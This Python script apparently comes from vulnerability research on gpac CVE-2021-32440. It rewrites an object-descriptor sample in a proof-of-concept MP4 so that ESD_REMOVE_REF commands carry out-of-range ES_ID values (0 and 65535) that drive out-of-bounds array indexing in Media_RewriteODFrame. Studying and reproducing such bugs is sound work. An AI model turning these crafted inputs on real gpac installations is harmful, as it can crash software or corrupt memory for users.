#!/usr/bin/env python3
"""Craft branch-3 (ESD_REMOVE_REF) sibling probe files for gpac.cve-2021-32440.

The dataset PoC reaches only branch 1 (OD_UPDATE) of Media_RewriteODFrame.
Branch 3 handles the ESD_REMOVE_REF command (tag 0x07) and indexes
mpod->trackIDs[esdR->ES_ID[i] - 1] for each 16-bit ES_ID in the command,
with the same invariant 1 <= ES_ID <= trackIDCount (= 3 here).

This script rewrites the 33-byte object-descriptor sample of the PoC
(file offset 51480, length 33) in place, keeping the same length so the
sample-size and chunk-offset tables stay valid, with a single
ESD_REMOVE_REF command:

  tag  = 0x07                 (GF_ODF_ESD_REMOVE_REF_TAG)
  size = 0x80 0x80 0x80 0x1C  (expandable length 28, padded to fill 33 bytes)
  body = ODID(10 bits)+6 align = 0x02 0x80 (ODID 10), then 13 16-bit ES_IDs

The first ES_ID is the probed value; the remaining 12 are 0x0001 (valid).
The command decoder (gf_odf_read_esd_remove) reads NbESDs = (28-2)/2 = 13,
and branch 3 indexes trackIDs for ES_ID[0] first, so the first value decides
the result.

Usage: python3 scripts/odfref_make_sibling.py SRC_POC OUTDIR
"""
import struct
import sys
from pathlib import Path

SAMP_OFF = 51480
SAMP_LEN = 33
TRACKID_COUNT = 3
# name -> first ES_ID value
CASES = {"b3_tr0": 0, "b3_valid": 2, "b3_oob": 65535}


def build_sample(first_esid):
    b = bytearray()
    b += b"\x07"                      # ESD_REMOVE_REF tag
    b += b"\x80\x80\x80\x1c"          # expandable size = 28, 4-byte encoding
    b += struct.pack(">H", (10 << 6)) # ODID = 10 in top 10 bits, 6 align bits
    ids = [first_esid] + [1] * 12     # 13 ES_IDs
    for v in ids:
        b += struct.pack(">H", v)
    assert len(b) == SAMP_LEN, len(b)
    return bytes(b)


def main():
    src, outdir = sys.argv[1], Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    data = bytearray(Path(src).read_bytes())
    for name, first in CASES.items():
        buf = bytearray(data)
        buf[SAMP_OFF:SAMP_OFF + SAMP_LEN] = build_sample(first)
        p = outdir / f"{name}.mp4"
        p.write_bytes(buf)
        inrange = 1 <= first <= TRACKID_COUNT
        print(f"{name}\tES_ID[0]={first}\tin_range={int(inrange)}\t{p}")


if __name__ == "__main__":
    main()
